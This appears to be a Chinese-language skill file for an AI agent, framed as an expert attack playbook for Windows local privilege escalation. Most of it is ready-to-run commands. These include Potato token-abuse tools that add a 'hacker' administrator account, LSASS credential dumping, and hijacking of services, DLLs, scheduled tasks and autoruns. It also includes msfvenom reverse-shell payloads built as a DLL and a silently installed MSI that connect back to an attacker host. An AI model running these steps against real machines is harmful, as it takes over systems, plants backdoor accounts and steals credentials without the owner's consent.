---
name: windows-privilege-escalation
description: >-
  Windows 本地提权——在 Windows 上有低权限 shell 并需经令牌滥用提权时用。
category: system
layer: technique
tags: [technique, system, windows, privilege, escalation]
---

# 技能：Windows 本地权限提升 — 专家攻击剧本

> **加载判据**：Windows 提权专家技术。

## 1. 枚举清单

### 系统上下文

```cmd
whoami /all                        & REM 当前用户、组、权限
systeminfo                         & REM 操作系统版本、补丁、架构
hostname                           & REM 机器名
net user %USERNAME%                & REM 所属组
```

### Token 权限（关键）

```cmd
whoami /priv
```

| 权限 | 提权路径 |
|---|---|
| `SeImpersonatePrivilege` | Potato 家族利用（§2） |
| `SeAssignPrimaryTokenPrivilege` | token 操纵、Potato 变体 |
| `SeDebugPrivilege` | dump LSASS、注入 SYSTEM 进程 |
| `SeBackupPrivilege` | 读取任意文件（SAM/SYSTEM/NTDS.dit） |
| `SeRestorePrivilege` | 写入任意文件（DLL 劫持、服务二进制文件） |
| `SeTakeOwnershipPrivilege` | 获取任意对象的所有权 |
| `SeLoadDriverPrivilege` | 加载存在漏洞的内核驱动 → 内核利用 |

### 服务与计划任务

```cmd
sc query state= all                & REM 所有服务
wmic service get name,displayname,pathname,startmode | findstr /i "auto"
schtasks /query /fo LIST /v        & REM 详细计划任务列表
```

### 已安装软件与补丁

```cmd
wmic product get name,version
wmic qfe list                      & REM 已安装补丁
```

### 网络与凭据

```cmd
netstat -ano                       & REM 监听端口 + PID
cmdkey /list                       & REM 已保存的凭据
dir C:\Users\*\AppData\Local\Microsoft\Credentials\*
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul
```## 2. Token 操纵与 Potato 利用

### SeImpersonatePrivilege 滥用

服务账户（IIS AppPool、MSSQL 等）通常持有 `SeImpersonatePrivilege`。这使你可以模拟任何呈现给你的 token。

| 工具 | 操作系统支持 | 协议 | 备注 |
|---|---|---|---|
| **JuicyPotato** | Win7–Server2016 | COM/DCOM | 需要有效 CLSID；Server2019+ 已修补 |
| **RoguePotato** | Server2019+ | OXID resolver 重定向 | 需要在 135 端口上有可控机器 |
| **PrintSpoofer** | Win10/Server2016-2019 | 通过 Print Spooler 的命名管道 | 简单、快速；Spooler 必须运行 |
| **SweetPotato** | 广泛 | COM + Print + EFS | 组合多种技术 |
| **GodPotato** | Win8–Server2022 | DCOM RPCSS | 在最新的已打补丁系统上可用 |

```cmd
# PrintSpoofer（现代系统最简单）
PrintSpoofer64.exe -i -c "cmd /c whoami"

# GodPotato（兼容性最广）
GodPotato.exe -cmd "cmd /c net user hacker P@ss123 /add && net localgroup administrators hacker /add"

# JuicyPotato（遗留系统）
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami" -t * -c {CLSID}
```

### SeDebugPrivilege 滥用

```powershell
# dump LSASS（如果 SeDebugPrivilege 已启用）
procdump -ma lsass.exe lsass.dmp

# 或者迁移到 SYSTEM 进程
# Meterpreter: migrate to winlogon.exe / services.exe
```## 3. 服务配置错误

### 未加引号的服务路径

```cmd
# 查找带空格的未加引号路径
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """
```

如果路径是 `C:\Program Files\My App\service.exe`，Windows 会依次尝试：
1. `C:\Program.exe`
2. `C:\Program Files\My.exe`
3. `C:\Program Files\My App\service.exe`

把恶意二进制文件放在第一个可写的位置。

### 服务权限薄弱

```cmd
# 用 accesschk（Sysinternals）检查服务 ACL
accesschk64.exe -wuvc * /accepteula
# 关注：SERVICE_CHANGE_CONFIG、SERVICE_ALL_ACCESS
```

```cmd
# 重新配置服务以运行攻击者的二进制文件
sc config vuln_svc binpath= "C:\temp\rev.exe"
sc stop vuln_svc
sc start vuln_svc
```

### 可写的服务二进制文件

```cmd
# 检查当前用户是否可写服务二进制文件路径
icacls "C:\Program Files\VulnApp\service.exe"
# (F) = 完全控制，(M) = 修改，(W) = 写入 → 替换二进制文件
```## 4. DLL 劫持

### DLL 搜索顺序（标准）

1. 可执行文件所在目录
2. `C:\Windows\System32`
3. `C:\Windows\System`
4. `C:\Windows`
5. 当前目录
6. `%PATH%` 中的目录

### 利用

```cmd
# 查找缺失的 DLL（使用 Process Monitor）
# 过滤条件：Result=NAME NOT FOUND，Path 以 .dll 结尾

# 编译恶意 DLL
# msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f dll > evil.dll

# 放在真实 DLL 位置之前的可写目录中
```

### 已知的幽灵 DLL 目标

| 应用 | 缺失的 DLL | 投放位置 |
|---|---|---|
| 各类 .NET 应用 | `profapi.dll` | 应用目录 |
| Windows 服务 | `wlbsctrl.dll` | `%PATH%` 可写目录 |
| 第三方更新程序 | `VERSION.dll` | 应用目录 |
## 5. ALWAYSINSTALLELEVATED

```cmd
# 检查两个注册表键 —— 两者都必须设为 1
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

```cmd
# 生成 MSI payload
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f msi > evil.msi
msiexec /quiet /qn /i evil.msi
```## 6. 计划任务滥用

```cmd
# 枚举带有可写脚本或缺失二进制文件的任务
schtasks /query /fo LIST /v | findstr /i "Task To Run\|Run As User\|Schedule Type"

# 检查任务二进制文件的权限
icacls "C:\path\to\task\binary.exe"

# 如果可写：替换二进制文件，等待任务执行
# 如果缺失：在预期路径放置你的二进制文件
```

### 通过 PowerShell 创建计划任务

```powershell
# 如果你能创建任务（低权限下不太可能，绕过 UAC 后有用）
$action = New-ScheduledTaskAction -Execute "C:\temp\rev.exe"
$trigger = New-ScheduledTaskTrigger -AtLogon
Register-ScheduledTask -TaskName "Updater" -Action $action -Trigger $trigger -User "SYSTEM"
```## 7. 注册表自启动项

```cmd
# 检查可写的自启动位置
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce

# 用 accesschk 检查权限
accesschk64.exe -wvu "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /accepteula
```

如果某个自启动项指向可写路径 → 替换二进制文件或注入新条目。
## 8. 命名管道模拟

```powershell
# 服务账户创建命名管道，诱使 SYSTEM 进程连接
# 随后模拟连接客户端的 token

# PrintSpoofer 利用 Print Spooler 实现这一点：
PrintSpoofer64.exe -i -c powershell.exe
```

自定义命名管道服务端（需要 SeImpersonatePrivilege）：
```powershell
# 创建管道 → 迫使 SYSTEM 连接 → ImpersonateNamedPipeClient() → 获得 SYSTEM token
```## 9. 自动化工具

| 工具 | 用途 | 命令 |
|---|---|---|
| **winPEAS** | 全面的 Windows 枚举 | `winPEASx64.exe` |
| **PowerUp** | 服务/DLL/注册表配置错误检查 | `Invoke-AllChecks` |
| **Seatbelt** | 面向安全的主机调查 | `Seatbelt.exe -group=all` |
| **SharpUp** | PowerUp 检查的 C# 移植 | `SharpUp.exe audit` |
| **PrivescCheck** | PowerShell 提权检查器 | `Invoke-PrivescCheck` |
| **BeRoot** | 常见配置错误发现工具 | `beRoot.exe` |
## 10. 权限提升决策树

```
Windows 上的低权限 shell
│
├── whoami /priv → 是否有 SeImpersonatePrivilege？
│   ├── 有 → Potato 家族（§2）
│   │   ├── Server2019+/Win11 → GodPotato 或 PrintSpoofer
│   │   ├── Server2016/Win10 → PrintSpoofer 或 SweetPotato
│   │   └── 更旧版本 → JuicyPotato（需要 CLSID）
│   └── 是否有 SeDebugPrivilege？ → dump LSASS / 进程注入
│
├── 服务配置错误？
│   ├── 带空格的未加引号路径 + 可写目录？ → 投放二进制文件（§3）
│   ├── 服务上有 SERVICE_CHANGE_CONFIG？ → 重新配置 binpath（§3）
│   └── 服务二进制文件可写？ → 替换可执行文件（§3）
│
├── DLL 劫持机会？
│   ├── 搜索路径中缺失 DLL？ → 投放恶意 DLL（§4）
│   └── %PATH% 中有可写目录？ → 投放 DLL（§4）
│
├── 是否设置 AlwaysInstallElevated？
│   └── HKLM+HKCU 都为 1 → MSI payload（§5）
│
├── 计划任务滥用？
│   ├── 任务以 SYSTEM 运行且二进制文件可写？ → 替换（§6）
│   └── 任务引用了缺失的二进制文件？ → 投放二进制文件（§6）
│
├── 注册表自启动项可写？
│   └── 二进制路径可写 → 下次登录/重启时替换（§7）
│
├── 是否需要绕过 UAC？（中等完整性 → 高完整性）
│   └── 加载 UAC_BYPASS_METHODS.md
│
├── 已保存的凭据？
│   ├── cmdkey /list → runas /savecred
│   ├── 注册表中的自动登录？ → 明文凭据
│   └── WiFi 密码、浏览器凭据、DPAPI
│
└── 以上都不可用？
    ├── 运行 winPEAS 做全面扫描
    ├── 检查内部服务（netstat -ano）
    ├── 查找敏感文件（unattend.xml、web.config、*.config）
    └── 检查内核漏洞（systeminfo → Windows Exploit Suggester）
```
